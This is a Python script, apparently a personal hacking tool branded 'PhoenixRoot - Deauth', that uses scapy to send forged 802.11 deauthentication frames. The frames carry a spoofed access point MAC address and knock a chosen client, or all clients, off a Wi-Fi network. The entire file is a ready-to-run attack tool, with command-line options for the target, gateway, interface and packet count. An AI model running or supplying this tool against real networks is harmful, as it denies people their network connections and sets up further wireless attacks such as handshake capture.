import sys
import argparse
from scapy.all import *
from rich.console import Console
from rich.panel import Panel
from rich.text import Text

console = Console()

def banner():
    banner_text = Text("Welcome Mr. fury577", style="bold cyan")
    console.print(Panel(banner_text, title="[bold red]PhoenixRoot - Deauth[/bold red]", subtitle="Wi-Fi Deauthentication Tool", border_style="red"))

def deauth(target_mac, gateway_mac, iface, count):
    # Dot11: 802.11 frame, type=0 (Management), subtype=12 (Deauthentication)
    # addr1: Target MAC, addr2: Source MAC (AP), addr3: Source MAC (AP)
    packet = RadioTap()/Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)/Dot11Deauth(reason=7)
    
    console.print(f"[bold yellow][!] Sending {count} deauth packets to {target_mac} from {gateway_mac} on {iface}...[/bold yellow]")
    sendp(packet, iface=iface, count=count, inter=0.1, verbose=False)
    console.print("[bold green][+] Done.[/bold green]")

def main():
    banner()
    parser = argparse.ArgumentParser(description="Wi-Fi Deauthentication Tool")
    parser.add_argument("-t", "--target", help="Target MAC address (e.g., AA:BB:CC:DD:EE:FF). Use FF:FF:FF:FF:FF:FF for broadcast.")
    parser.add_argument("-g", "--gateway", help="Gateway (AP) MAC address.")
    parser.add_argument("-i", "--interface", help="Network interface in monitor mode.")
    parser.add_argument("-c", "--count", type=int, default=100, help="Number of deauth packets to send (default: 100).")
    
    args = parser.parse_args()
    
    if not args.target or not args.gateway or not args.interface:
        parser.print_help()
        return

    try:
        deauth(args.target, args.gateway, args.interface, args.count)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] Interrupted by user.[/bold red]")
    except Exception as e:
        console.print(f"[bold red][!] Error: {e}[/bold red]")

if __name__ == "__main__":
    main()
